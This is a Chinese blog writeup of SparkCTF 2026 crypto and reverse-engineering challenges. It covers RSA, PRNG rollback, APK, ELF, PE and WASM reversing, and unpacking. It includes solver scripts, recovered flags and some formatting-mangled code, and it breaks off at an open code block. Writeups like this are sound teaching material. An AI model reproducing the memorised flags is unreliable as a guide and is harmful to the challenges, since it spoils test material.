---
title: "SparkCTF 2026 Writeup"
description: "SparkCTF 2026 全方向题解：Crypto、Re、Misc、Web、Pwn。"
date: 2026-11-08 22:48:00 +0800
slug: sparkctf2026-writeup
categories:
    - CTF
tags:
    - SparkCTF2026
    - Writeup
image: cover.png
math: true
draft: false
---

> 这是一份 SparkCTF 2026 的完整 writeup，覆盖 Crypto、Re、Misc、Web、Pwn 五个方向。
> 内容按方向整理，包含题目分析、解题思路与完整 exp。

## Crypto

### Crypto环境入门小指南
没啥说的，装好sage然后sage SageTest.sage就弹出来了

### RSA1
stage1没话说，直接解密   ![Pasted image 20261003074258](image-001.png)

stage2看py是三素数RSA，只给那仨没法解，只能考虑明文比那个素因子小  
打出来看看

```python
dp = inverse(65537, p2 - 1)   # 用那一个齿轮，单独算出"该倒转多少格"
m  = pow(c2, dp, p2)          # 在这口小钟上倒着转回来
print(long_to_bytes(m))       # b'Ci@l1o!}'  

```

测试

```python
m = pow(c2, dp, p2) 
候选 = long_to_bytes(m) # 三个判据，全中就是真明文 
print(候选.isascii() and 候选.isprintable()) # 是不是可打印字符 
print(候选.endswith(b'}')) # 是不是以 } 收尾 print(pow(m, 65537, n2) == c2)
```

### RSA2
```
hint =(a1p+b+q)^(q'p-1)+1) mod p
```
费马小定理把大幂抹平为 hint 三b+q (mod p)（ 也就是 `b + q` 除以 p 的余数）.p、q 都是 512 位素数，题目还特意保证 `q > p`，所以 q 最多不到 2p，圈数 t 只可能是 1 或 2（b 才 20 位，小到可以忽略）。  
→ 于是 `q = hint + t·p − b`，未知量只剩一个很小的 b 和一个几乎确定的 t。代入n=p·q得二次方程，枚举小素数b即可拆n得到p、q，就变成普通RSA了，给出c
时顺带解出明文。实则不是很懂，不过这东西可复现搞一次代码就行
### prng_1
读代码，发现是标准的模素数 LCG，啥都给了直接回滚种子  
（后记：为什么我们oj作业要做这个啊）![shot_B_flag](image-002.png)

### prng_2
读代码知他是分成两段分别进行十次 
seed = (a\*seed+b)%n
并且每段交了可逆过程的结果，且已知n，于是可以直接解出a和b
![Pasted image 20261105125611](image-003.png)
然后就回归到已知a，b，n回滚种子的题了（后半段同理）
![Pasted image 20261105125018](image-004.png)


### Bitwise_shuffle
读代码

```python
from Crypto.Util.number import *
from random import *
flag = b'flag{...}'
m = bytes_to_long(flag)   
assert m.bit_length() == 279
#去看看运算顺序 , 我提醒过你了哦
def reorder_280(n: int) -> int:
    MASK = (1 << 70) - 1  
    return (MASK & ~n >> 70) << 210 | (MASK ^ n & MASK) << 70 | (MASK & n >> 210) << 140 | n >> 140 & MASK

key = getrandbits(280)
add =  ...
mask =  ... #nothing
hint = key ^ mask + add

print('add = ' , add)
print('mask = ' , mask)
print('hint = ' , hint)

c = reorder_280(key ^ m * 2)
print('c = ' , c)

'''
add =  623891754768264982074990776350111439751848797986979475190050881280504431
mask =  119168826420107867655204158289538650529930738740292127546479178481229984377
hint =  405249600549475246336440017829026242299076021264488127281336714447289062387521696099
c =  1551930951702112403311280008876925661361066974605463501990112296888076500634344458692



**去看看运算顺序，我提醒过你了哦**

题目数据流如下：

```
```
m (flag)  ──×2 ──►  key ^ (m\*2)  ──reorder_280──►  c
key, mask, add  ──►hint = key ^ mask + add──►  hint
```

我们要从 `c` 反推出 `m`，需要解决两个问题：

1. **恢复 `key`**：题目只给了 `hint`、`mask`、`add`，需要用 `hint` 反算出 `key`。
2. **逆向 `reorder_280`**：`reorder_280` 是一个把 280-bit 数按 70-bit 分块重排（并取反）的置换函数，需求出它的逆函数。

源码中：

```python
hint = key ^ mask + add
```

Python 中 **算术运算符 `+` 的优先级高于位运算符 `^`**（`^` 优先级甚至比 `|` 还低）。所以真实结合方式是：

```python
hint = key ^ (mask + add)
```

于是直接反推拿到key

```python
key = hint ^ (mask + add)
```

再往下看

```python
def reorder_280(n: int) -> int:
    MASK = (1 << 70) - 1  
    return (MASK & ~n >> 70) << 210 | (MASK ^ n & MASK) << 70 | (MASK & n >> 210) << 140 | n >> 140 & MASK
```

`MASK = (1 << 70) - 1`，先把1往右移70位再借位，即清空70位以后的高位（我理解的有点模糊，就这样吧）

280 = 70 × 4，所以把输入 `n` 从低到高切成 4 块：`B0`（bit 0–69）、`B1`（bit 70–139）、`B2`（bit 140–209）、`B3`（bit 210–279）。

`return` 用 `|`拼起来。

所以题目代码做的事是这样的：

|     | 题目                | 梳理清楚                  | 结果块          | 顺序             |
| --- | ----------------- | --------------------- | ------------ | -------------- |
| 1   | `MASK & ~n >> 70` | `MASK & (~(n >> 70))` | `~B1 & MASK` | 再 `<<210` → 块3 |
| 2   | `MASK ^ n & MASK` | `MASK ^ (n & MASK)`   | `~B0 & MASK` | 再 `<<70` → 块1  |
| 3   | `MASK & n >> 210` | `MASK & (n >> 210)`   | `B3`         | 再 `<<140` → 块2 |
| 4   | `n >> 140 & MASK` | `(n >> 140) & MASK`   | `B2`         | 块0             |

> `~n >> 70` 中，`>>` 优先于 `~`，所以是 `(~n) >> 70`。Python 整数是任意精度的，负数右移是**算术右移**（补符号位 1），因此 `(~n) >> 70 == ~(n >> 70)`，这一项实际是「对 B1 取反」。

$\text{输出} = B_2 \;|\; \lnot B_0 \ll 70 \;|\; B_3 \ll 140 \;|\; \lnot B_1 \ll 210$

即块的排列（低 → 高）为：**B2, ~B0, B3, ~B1**，其中 B0、B1 两块被按位取反。

然后逆向，把对应的名字放回去，遇到取反的块再 XOR 一次 `MASK` 还原即可。

```python
def undo(r: int) -> int:
    B2 = r & MASK                     # 块0 来自 B2
    B0 = ((r >> 70)  & MASK) ^ MASK   # 块1 = ~B0，取反还原
    B3 = (r >> 140) & MASK            # 块2 = B3
    B1 = ((r >> 210) & MASK) ^ MASK   # 块3 = ~B1，取反还原
    return B0 | B1 << 70 | B2 << 140 | B3 << 210
```

`c = reorder_280(key ^ m * 2)`，其中 `key ^ m * 2` 里 **`*` 优先于 `^`**，所以是 `key ^ (m * 2)`

处理流程：

1. `x = undo(c)` → 得到 `x = key ^ (m * 2)`
2. `m2 = x ^ key` → 得到 `m * 2`
3. `m = m2 >> 1` → 除以 2（末位一定是 0，因为乘过 2）
4. `long_to_bytes(m)` → 得到 flag

---

所以完整exp如下

```python
from Crypto.Util.number import long_to_bytes

add  = 623891754768264982074990776350111439751848797986979475190050881280504431
mask = 119168826420107867655204158289538650529930738740292127546479178481229984377
hint = 405249600549475246336440017829026242299076021264488127281336714447289062387521696099
c    = 1551930951702112403311280008876925661361066974605463501990112296888076500634344458692

# ---- 关键点 1：+ 优先于 ^ ----
key = hint ^ (mask + add)
print("key bits =", key.bit_length())      # 278

MASK = (1 << 70) - 1

def reorder_280(n: int) -> int:
    return (MASK & ~n >> 70) << 210 | (MASK ^ n & MASK) << 70 | (MASK & n >> 210) << 140 | n >> 140 & MASK

# ---- 关键点 2：逆向分块重排 ----
def undo(r: int) -> int:
    B2 = r & MASK
    B0 = ((r >> 70)  & MASK) ^ MASK
    B3 = (r >> 140) & MASK
    B1 = ((r >> 210) & MASK) ^ MASK
    return B0 | B1 << 70 | B2 << 140 | B3 << 210

x = undo(c)                         
assert reorder_280(x) == c, "reorder 逆运算失败"
m2 = x ^ key                        # m * 2
assert m2 & 1 == 0
m = m2 >> 1
print("m bits =", m.bit_length())   # 279，与源码断言一致
print(long_to_bytes(m))
```

运行输出：

```
key bits = 278
m bits = 279
b'flag{b1n@ry_15_ba51c_@nd_1mp0r7@n7}'
```

### Layered Crypt
读代码,把明文m维吉尼亚到text1，再用multi_encode2得到text2，最后逐字符递增凯撒得到 code.txt
维吉尼亚和凯撒没啥说的，解释一下multi
```python
def multi_encode2(plaintext: str, iterations: int = 10000) -> str:  
  
    data = plaintext.encode('utf-8')  
    for _ in tqdm(range(iterations)):        choice = random.choice(['b16', 'b32', 'b64'])  
        if choice == 'b16':            data = base64.b16encode(data)        elif choice == 'b32':  
            data = base64.b32encode(data)        else:  # b64            data = base64.b64encode(data)    return data.decode('utf-8')
```
看看iterations
```python
iterations = random.randint(1 , 100)
```
随机base种类次数，每次通过看可打印字符看是否继续解，看b16 只有 `0-9A-F`，b32 是 `A-Z2-7` 加末尾 `=`，b64 是大小写数字加 `+/=`来判断base种类，那拿脚本直接爆了
![Pasted image 20261106223111](image-005.png)

### DLP
这个题阶太大了，不能用大步小步法。。。
根据提示再对应网上资料知这道题要用**Pohlig-Hellman算法**
p-1 只由很小的素数幂相乘而成，所以原本 1015 bit 的离散对数，可以拆成 10 个「小问题」分别求解，再用中国剩余定理拼回 x。
记个笔记
在模 p 的世界里，指数是「按 p-1 转圈」的。中国剩余定理说：知道一个大数除以 `2^32` 余几、除以 `3^21` 余几……就能唯一拼回这个大数。于是「求 x」变成「分别求 x 在每个小模数下的余数」。每个小问题里，把 x 写成 q 进制**逐位**猜，每一位只有 q 种可能（q ≤ 29），暴力试一下就中
## Re

### 阿萨拉下班指南·一：机密档案
一扫小小upx1，开！  
![Pasted image 20261003224105](image-006.png)

![Pasted image 20261003224610](image-007.png)  
然后IDA，找字符串  
发现evac request accepted，看交叉引用

```
if ( fgets(Buffer, 160, v1) && (v2 = sub_1400014FF(Buffer), (unsigned int)sub_14000167F(Buffer, v2)) )
  {
    puts("evac request accepted");
    return 0LL;
```

sub_1400014FF是砍掉末尾的\r和\n  
sub_14000167F查格式：长度，flag{}，and只有**数字、小写字母、下划线**合法  
sub_1400015A8是加密节，不过里边的key都是给定的，可以逆序直接解  
往后看到sub_140001629是`^` 再 `|=` —— **异或相等得 0**，就是和byte_140004010比较，所以拿byte_140004010往sub_1400015A8解密就拿到flag了

### 曼波维修部·一：你先别急，让它跑一下
扫一下发现是linux ELF(然后发现没必要扫)，IDA逆向  
![Pasted image 20261003171843](image-008.png)  
查strings，显然看到flag（字符串哈，不是得到flag）查交叉引用，奇怪的是进了sub_1208，读一下main，sub_1208和sub_1526的值同为真时accepted  
sub_1208检查flag格式，sub_1526执行sub_1441(a1, s1)然后拿处理后的字符串和unk_2080比  
看到sub_1441对byte_4020进行调用处理，看一下交叉引用，找到sub_1325,是做一坨运算存进byte_4020,里边的数据是都存好的，不理  
于是断掉1441来调试读出（不想算，关于生产力的进步往往来自于懒惰）刚好学会gdb  
![Pasted image 20261003194548](image-009.png)  
那么拿到byte_4020就差sub_1441的逆运算了,let 么 have a look unk_2080  
![Pasted image 20261003201613](image-010.png)  
sub_1441 正向是：xor key then 循环左移1位 then 重排，直接逆运算  
`dst[j] = v6[(j+19)%24]`逆向为`v6[k] = 密文[(k+5) % 24]`这个没咋见过啊，没招硬解  
循环左移1位逆向为循环右移 1 位（好像是废话）  
异或逆向再异或一遍即可  
这就没啥放的，解出来就是flag

### 提瓦特委托局·一：欢迎来到逆向世界

直接ida，Ctrl+shift+F12看一下字符串得到三个part的提示  
![Pasted image 20261003161946](image-011.png)

![Pasted image 20261003161750](image-012.png)  
part1就在下面不过删了个f，可能是不想被直接搜到  
part2回节名得到  
![Pasted image 20261003162019](image-013.png)  
part3看看exports也发现个  
![Pasted image 20261003162716](image-014.png)  
拼起来即得flag{welcome_t0_reverse_wor1d!}(最后答案是一句有意义的话哦)

### 银河售后中心·一：垃圾桶也要验证码？
捡垃圾来了  
apk常规改后缀为zip打开看，然后开jadx，搜一下入口调用（后来才会的，一开始是乱搜搜galactic搜到的来着）

```bash
strings -a -e l -n 4 ext/AndroidManifest.xml | grep -iE "MAIN|LAUNCHER"

```

发现  
TARGET = "IVQHKgkWY1AdJRZJMEUAFAIRNEUcFBZY"  
and调用他的代码块  
![Pasted image 20261003221550](image-015.png)  
于是查这些函数（是什么鬼东西）  
\*\**string.substring(start, end)*

- ***参数***: start: 必需。非负的整数，表示起始位置。 end: 可选。非负的整数，表示结束位置（至多，但不包括）。如果省略，则提取字符串的其余部分。
- 返回新字符串，该字符串值包含原始字符串的一个子字符串，其内容是从 *start* 处到 *end - 1* 处的所有字符，其长度为 *end - start*。
- 如果参数 *start* 与 *end* 相等，则返回空串。
- 如果 *start* 比 *end* 大，则在提取子串之前会先交换这两个参数。
- 返回的子串长度始终等于 *end - start*。
- 不接受负的参数。  
  so `String strSubstring = str.substring(5, str.length() - 1);`是把flag{}砍掉了

```java
if (strSubstring.charAt(i) < '!' || strSubstring.charAt(i) > '~') return false;
```

检查是否全为可打印字符

然后看找mask和order，在zip里看到了  
那直接解了，代码如下：（后补的，懒得再逆一遍了）

```python
import base64

TARGET = "IVQHKgkWY1AdJRZJMEUAFAIRNEUcFBZY"
bArr = base64.b64decode(TARGET)

order = [...]   # 填 this.order 的值
mask  = [...]   # 填 this.mask 的值

orig = [0] * (max(order) + 1)
for i in range(24):
    orig[order[i]] = bArr[i] ^ mask[i % len(mask)]

print(bytes(orig).decode('ascii'))

```

### 只是一只小蛇 
查一下，知pyinstaller
![Pasted image 20261107185455](image-016.png)

开IDA看看strings，发现是自定义base64字母表。key是m4nb0key
读main，正向 o=d^k^prev 两边再 XOR 一次 k\^prev,那没啥说了，解就完了

### 曼波维修部·二：你还没上班，它已经下班了
查一下
![Pasted image 20261107203019](image-017.png)
linux ELF，开IDA看一下main，
![Pasted image 20261107204850](image-018.png)
这道题不能动调。。。当时卡老久还以为是我的问题
sub_1228查格式，进1477看发现13D6是加密的函数，解即可
![Pasted image 20261107205152](image-019.png)

### 银河售后中心·二：黑塔女士，别转了
apk用jadx，翻一下找到MainActivity翻到
```java
private static final int[] ORDER = {7, 12, 17, 22, 3, 8, 13, 18, 23, 4, 9, 14, 19, 0, 5, 10, 15, 20, 1, 6, 11, 16, 21, 2};

public static boolean check(String str) {
    if (str == null || str.length() != 30 || !str.startsWith("flag{") || !str.endsWith("}")) return false;
    String strSubstring = str.substring(5, 29);
    for (int i = 0; i < 24; i++) { char c = strSubstring.charAt(i); if (c < '!' || c > '~') return false; }
    byte[] bytes = strSubstring.getBytes(StandardCharsets.US_ASCII);
    byte[] bArr = new byte[24];
    for (int i2 = 0; i2 < 24; i2++) bArr[i2] = bytes[ORDER[i2]];
    return NativeDesk.verifyTicket(bArr);
}

```
对每个字符根据位置做置换运算，故可以求逆，直接解出flag
### 提瓦特委托局·二：前面的区域，以后再来吧
进IDA看看字符串，发现莫名的jumpout，得出花指令混淆，之前听ai讲可以动调跳过混淆，不过感觉有点蒙的成分，and搞了个去混淆的代码，逻辑是自动记录旧 F5 → 填 NOP → 重建 → 导出新 F5；也可用 `idat.exe -A -S` 批处理，所以不需要了
去混淆后校验过程
```
_BOOL8 sub_140001B46(__int64 in) {
  _BYTE key[16], buf[28]; int i;
  for (i=0;i<=23;++i) buf[i] = *(in + byte_140014070[i]);  // ① 按表置换
  sub_140001892(key);                                      // ② 生成 16B 密钥
  sub_14000191B(buf, 24, key, 16);                          // ③ RC4
  return memcmp(buf, &unk_140014090, 0x18) == 0;            // ④ 比 24 字节常量
}

```
那没啥说的，解就完了
### 不可逆算法
看看strings，sha256不可逆（白说
`CFG receipt rendered above`可以知道是**Control Flow Graph，控制流图**（我又懂了）
于是看IDA view，发现**8 层的二叉决策树**，每层长这样：
  ```asm
  bt   rcx, 0x0        ; 测试 rcx 第 0 位
  jb   somewhere       ; 为 1 就跳走
  ```

![Pasted image 20261108013202](image-020.png)
发现有的七个，有的一个，可能指的亮暗，渲染一下即得flag
后记：复现的时候发现居然在IDA的graph view里能直接看出来？！好神奇的题目，但是给新手真恶心吧
![Pasted image 20261108014112](image-021.png)

### 阿萨拉下班指南·二：被篡改的标签
IDA上F5看眼，看到 TEA/XTEA熟悉的 32 轮结构，我说梦回PKW了
那没啥说的，解一下即可
### 银河售后中心·三：银狼把客服名字改了
进来依旧常规位置的mainactivity，看到check
![Pasted image 20261108193454](image-022.png)
看看TickVerifier
![Pasted image 20261108193549](image-023.png)
看到verifyTicket，知道逻辑，由动态注册进IDA看看so的逻辑
![Pasted image 20261108194726](image-024.png)

![Pasted image 20261108195404](image-025.png)
入口指针改到sub_B20,进去看看
![Pasted image 20261108195528](image-026.png)
`return memcmp(s1, &unk_620, 0x20) == 0`可以得到末端，再往回捋即可
其他数字：

| 用途            | 地址                | 值                                               |
| ------------- | ----------------- | ----------------------------------------------- |
| 初始链值 `chain₀` | `0x600`           | `27a10e8c5493f6b0d12e7a4865c039bf`              |
| SM4 主密钥       | `0x610`           | `5182d4a6c839e07b1265f3a9bc40de78`              |
| FK / CK       | `0x640` / `0x650` | `a3b1bac6 56aa3350...` / `00070e15 1c232a31...` |
| S-box         | `0x6D0`           | `d690e9fecce13db7...`                           |

### 提瓦特委托局·三：构造与混沌
扫完开IDA看看字符串，来到check
![Pasted image 20261108190839](image-027.png)
`sub_1400017A1`是格式检查
![Pasted image 20261108191644](image-028.png)
读下`sub_14000196F`,是按顺序执行`sub_1400018F3`，这个又是按`byte_140014140`执行，
![Pasted image 20261108192305](image-029.png)
看看case

| case  | 作用                                                                  |
| ----- | ------------------------------------------------------------------- |
| 0     | 置换：`tmp[j] = input[byte_140014070[j]]`，`v14=0`                      |
| 1     | `round<=5` → case2；`round==6` → case5（开始比对）                         |
| 2     | **核心变换**：`out[4r+k] = (bias[4r+k] + Σ_m M[4k+m]·tmp[4r+m]) % 0x101` |
| 3     | `v11 ^= out[4r] ^ 157*r`，纯干扰                                        |
| 4     | `++v14`                                                             |
| 5     | `v13=0`                                                             |
| 6     | `out[v13] == T[v13]` → case7；否则 → case9（失败）                         |
| 7     | `++v13`，24 个比完 → case8（成功）                                          |
| 8 / 9 | `v12 = 1 / 0`                                                       |
| 10    | `return v12`                                                        |
| 11    | `v11 ^= 0x13579BDF`，另一个干扰分支                                         |
故可解出flag
### 阿萨拉下班指南·三：你架着，我拆个包
![Pasted image 20261108192610](image-030.png)
upx.exe -d一下。进去常规strings+flag{找到check环节，
![Pasted image 20261108195716](image-031.png)
回到上一层
![Pasted image 20261108200649](image-032.png)
找到加密和表，即可解出flag
![Pasted image 20261108200751](image-033.png)
### 十重奇迹
打开发现是Godot，gdre
简单搜索一下flag
![Pasted image 20261108134940](image-034.png)
于是发现上面要满足那么多条件才return text也就是flag
```Godot
if seals.size() != 10:
	    return ""
```
必须恰好 10 个 seal
```Godot
for i in range(10):
        if seals[i] != golden_seal(i):
            return ""
```
和golden_seal里的逐个比较
```Godot
var data := FileAccess.get_file_as_bytes("res://assets/record.dat")
    if data.size() < 30:
        return ""
    if data.slice(0, 4) != "CLD1".to_ascii_buffer():
        return ""
    var count := (int(data[16]) << 8) | int(data[17])
    if data.size() != 18 + count + 8:
        return ""
```
校验record.dat，似乎没影响
```Godot
if _sha256(output).slice(0, 8) != data.slice(18 + count, data.size()):
        return ""
```
做sha256变换后要和data一样
可见关键在golden_seal
![Pasted image 20261108150345](image-035.png)
再往下看
```Godot
output = _ctr(encrypted, _derive_key(seals), nonce)
```
看看_ctr，
```Godot
for i in range(mini(16, cipher.size() - start)):
    plain.append(cipher[start + i] ^ stream[i])   // 唯一的明文来源
```
stream在哪？往上看
```Godot
var stream := _block(iv, key)
```
再看_block，发现这是拿 iv 当明文、用 key 加密
\_derive_key(seals)又是什么？看看函数
逻辑是26B 前缀 + \[序号1B + seal8B] × 10 + 20B 后缀  = 136 字节 → SHA256 → 取前 16 字节
所以逻辑梳理下来是这样：

<svg viewBox="0 0 680 608" width="100%" role="img" xmlns="http://www.w3.org/2000/svg">
<title>ChaldeaMiracle 解密逻辑总览</title>
<desc>常量派生的密钥与文件里的 nonce、密文汇入改版 SM4 的 CTR 解密，经三重校验后输出 flag。</desc>
<defs>
<marker id="arrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
<path d="M2 1L8 5L2 9" fill="none" stroke="#888780" stroke-width="1.5" stroke-linecap="round" stroke-linejoin="round"/>
</marker>
</defs>

<g>
<rect x="40" y="40" width="180" height="56" rx="8" fill="#3C3489" stroke="#AFA9EC" stroke-width="0.5"/>
<text x="130" y="60" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="14" font-weight="500" fill="#EEEDFE">golden_seal(i)</text>
<text x="130" y="78" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="12" fill="#CECBF6">常量串 → SHA256[4:12]</text>
</g>

<g>
<rect x="250" y="40" width="180" height="56" rx="8" fill="#0C447C" stroke="#85B7EB" stroke-width="0.5"/>
<text x="340" y="60" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="14" font-weight="500" fill="#E6F1FB">record.dat 头部</text>
<text x="340" y="78" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="12" fill="#B5D4F4">取 nonce，12 字节</text>
</g>

<g>
<rect x="460" y="40" width="180" height="56" rx="8" fill="#0C447C" stroke="#85B7EB" stroke-width="0.5"/>
<text x="550" y="60" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="14" font-weight="500" fill="#E6F1FB">密文段</text>
<text x="550" y="78" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="12" fill="#B5D4F4">51 字节 cipher</text>
</g>

<g>
<rect x="40" y="156" width="180" height="56" rx="8" fill="#3C3489" stroke="#AFA9EC" stroke-width="0.5"/>
<text x="130" y="176" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="14" font-weight="500" fill="#EEEDFE">_derive_key()</text>
<text x="130" y="194" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="12" fill="#CECBF6">key 16 字节</text>
</g>

<g>
<rect x="250" y="156" width="180" height="56" rx="8" fill="#0C447C" stroke="#85B7EB" stroke-width="0.5"/>
<text x="340" y="176" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="14" font-weight="500" fill="#E6F1FB">IV = nonce ‖ 块号</text>
<text x="340" y="194" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="12" fill="#B5D4F4">每块重算一次</text>
</g>

<g>
<rect x="250" y="268" width="180" height="56" rx="8" fill="#444441" stroke="#888780" stroke-width="0.5"/>
<text x="340" y="288" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="14" font-weight="500" fill="#F1EFE8">_block(IV, key)</text>
<text x="340" y="306" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="12" fill="#D3D1C7">改版 SM4，24 轮</text>
</g>

<g>
<rect x="170" y="352" width="300" height="56" rx="8" fill="#444441" stroke="#888780" stroke-width="0.5"/>
<text x="320" y="372" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="14" font-weight="500" fill="#F1EFE8">明文块 = 密文块 ^ 密钥流</text>
<text x="320" y="390" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="12" fill="#D3D1C7">逐字节异或，4 块拼接</text>
</g>

<g>
<rect x="190" y="448" width="300" height="56" rx="8" fill="#444441" stroke="#888780" stroke-width="0.5"/>
<text x="340" y="468" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="14" font-weight="500" fill="#F1EFE8">三重校验</text>
<text x="340" y="486" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="12" fill="#D3D1C7">sha256 前缀 · flag 格式 · 异或互逆</text>
</g>

<g>
<rect x="250" y="544" width="180" height="44" rx="8" fill="#3C3489" stroke="#AFA9EC" stroke-width="0.5"/>
<text x="340" y="566" text-anchor="middle" dominant-baseline="central" font-family="ui-sans-serif, system-ui, 'Segoe UI', sans-serif" font-size="14" font-weight="500" fill="#FAC775">flag{...}</text>
</g>

<path d="M130 96 V156" fill="none" stroke="#888780" stroke-width="1.5" marker-end="url(#arrow)"/>
<path d="M340 96 V156" fill="none" stroke="#888780" stroke-width="1.5" marker-end="url(#arrow)"/>
<path d="M550 96 V380 H470" fill="none" stroke="#888780" stroke-width="1.5" marker-end="url(#arrow)"/>
<path d="M130 212 V296 H250" fill="none" stroke="#888780" stroke-width="1.5" marker-end="url(#arrow)"/>
<path d="M340 212 V268" fill="none" stroke="#888780" stroke-width="1.5" marker-end="url(#arrow)"/>
<path d="M340 324 V352" fill="none" stroke="#888780" stroke-width="1.5" marker-end="url(#arrow)"/>
<path d="M320 408 V448" fill="none" stroke="#888780" stroke-width="1.5" marker-end="url(#arrow)"/>
<path d="M340 504 V544" fill="none" stroke="#888780" stroke-width="1.5" marker-end="url(#arrow)"/>
</svg>

于是可以解出flag

### 曼波维修部·三：重写了，但没完全重写
Linux x86-64 ELF，直接IDA
字符串一堆rustc，可见是rust，看看flag格式检索所在函数
![Pasted image 20261108184504](image-036.png)
- `if (a2 != 30) return 0;` —— 输入总长 30
- `*(_BYTE *)(a1 + 29) != 125` —— 第 30 个字节是 `}`（125）
- `sub_18DB0(a1, v12, a2, &off_58890)` —— `v12 = {a1, 5}`，即拿前 5 字节和 `off_58890` 比，就是 `flag{`
- `memcpy(dest, &unk_9C08, sizeof(dest))` —— 把置换表拷进来。注意这里 `dest` 被 IDA 识别成 `_QWORD[24]`，`sizeof` 是 **192** 字节，不是 24
一堆噪音啊，看看置换表
![Pasted image 20261108184918](image-037.png)
往下读，找到置换逻辑
```c
s[i] = *(_BYTE *)(a1 + dest[i] + 5);
```
再往下
```c
v22   = 0x2179654B74735572;
v8    = *((_BYTE *)&v23[-1] + i);   
v23[0]= 0x30626E344D743463;
v18[i]= *((_BYTE *)v23 + i) ^ v8;

```
好乱，再查一下上面俩地址即发现密文，先cyberchef解一下再根据置换表填回即可
### 第十一刻
看网页源代码
![Pasted image 20261107203457](image-038.png)
看app.js,找到vault.wasm
贴个看着不错的教程[逆向分析与破解WASM_wasm逆向-CSDN博客](https://blog.csdn.net/ningmengjing_/article/details/150775696)
```
wasm-decompile vault.wasm -o out.dcmp
```
反编译出c伪码就能解了

### 阿萨拉下班指南·四：你管这叫小保险？
根据之前ds老师的指导已经养成无脑strings的习惯
```shell
strings -n 4 challenge.exe | grep -i -E "nuitka|pyinstaller|python3|_MEI|go1\.|rustc"
```
可以看到NUITKA_ONEFILE，故直接解
```bash
nuitka_unpack.py challenge.exe extracted
```

把challenge扔进IDA老实一下，看下逻辑即可解出flag
为什么我记得我当时用x64dbg才搞出来的嘞

```python
KEY = b's4feKey!'
T = bytes([0x49,0x9e,0xa0,0xa2,0xc4,0xc7,0xe3,0x61,0x7e,0xcf,0xe4,0xf6,
           0x28,0x62,0x88,0xd6,0x02,0x5e,0x62,0x79,0xb1,0xbd,0xcd,0x17])

ordered, prev = [], 66
for t in range(24):
    ordered.append(((T[t] - prev) % 256) ^ KEY[t % 8])
    prev = T[t]                      # 上一步的输出就是下一步的 prev

data = [0]*24
for t in range(24):
    data[6*(t % 4) + t//4] = ordered[t] 
```

### 银河售后中心·四：小程序回执
微信小程序，发现在线反编译wxapkg的网站https://seewxapkg.keepbuild.cn
反编译出src
看看check.wasm
尝试一下wasmc
我去可以wasmc完编译再用ida，我真是大聪明（
![Pasted image 20261108222328](image-039.png)
wk真可以，笑死我了
`printf(Format: "flag{%s} -> check() = %u  %s\n", "wxapkg_wasm_hunt_3bytes!", v4, v5);`得flag
### 提瓦特委托局·四：向着星辰与1&￥……%！
没有壳，直接IDA
常规找到main再F5发现行不通
![Pasted image 20261108221730](image-040.png)
看一下flow graph发现1807在里面引用了三次，进去果真是，其实在memcmp下断点会更省事来着，不过太麻烦了我还是相信强运
还原一下
```c
void feistel_round(unsigned int *blk, int round)   // rcx=blk, edx=round
{
    unsigned int A = blk[0], B = blk[1];
    for (int k = 0; k <= 1; ++k) {
        unsigned int K = round_keys[round + k];   // 0x140014060
        unsigned int newB = rol32(B + K, 5) ^ K ^ A;
        A = B;
        B = newB;
    }
    blk[0] = A;
    blk[1] = B;
}
```
rol，逆为`B = A'`，`A = B' ^ K ^ rol32(A' + K, 5)`，于是倒序即得flag

### 只有一只中蛇
![Pasted image 20261108211726](image-041.png)
```bash
pyinstxtractor_ng.py nativecurrent.exe
```
![Pasted image 20261108213254](image-042.png)
看看verify
一大坨啊喂（
```c
while ( (unsigned int)v9 < 0x100 );
    v19 = 0;
    do
    {
      v20 = (char *)&v39[1] + v19;
      v21 = *v20;
      v22 = v19 + byte_180002160[v19 % 0xDuLL] + *v20;
      ++v19;
      v7 += v22;
      v23 = (char *)&v39[1] + v7;
      *v20 = *v23;
      *v23 = v21;
    }
```
简化得
```c
v22 = v19 + byte_180002160[v19 % 13] + *v20;   // i + key[i%13] + S[i]
v7 += v22;                                      // j += v22
swap(S[i], S[j]);
```
第二段
```c
v29 = v25 + 1;  v25 = v25 + 2;        // i 一轮 +2，同时用 i+1 和 i+2 两个位置
v33 = 7 * v28 + 68;                   // = 7(k+1) + 61
v34 = (7*v28 + 61) ^ EXP[k] ^ input[k] ^ ks[k];     // 第 k 字节的差
v27 |= v34 | (第 k+1 字节的差);        // OR 累积
while (v28 < 0x22);                   // 34 字节全部跑完
if (v27 != 0) return False;
```
所以回退即得
### 空空的蛇
大调查过的写简单些（
DIE一下，发现是python3.13
回看才发现ai当时叫我打开看眼，有输入提示、有对错反馈 → 校验型题目，flag 是输入而非内置文件。虽然不知有啥用（
用pyinstxtractor.py来extract一下
main是裸marshal流，懒得补pyc和magic了，用python3.13直接dis一下
```python 
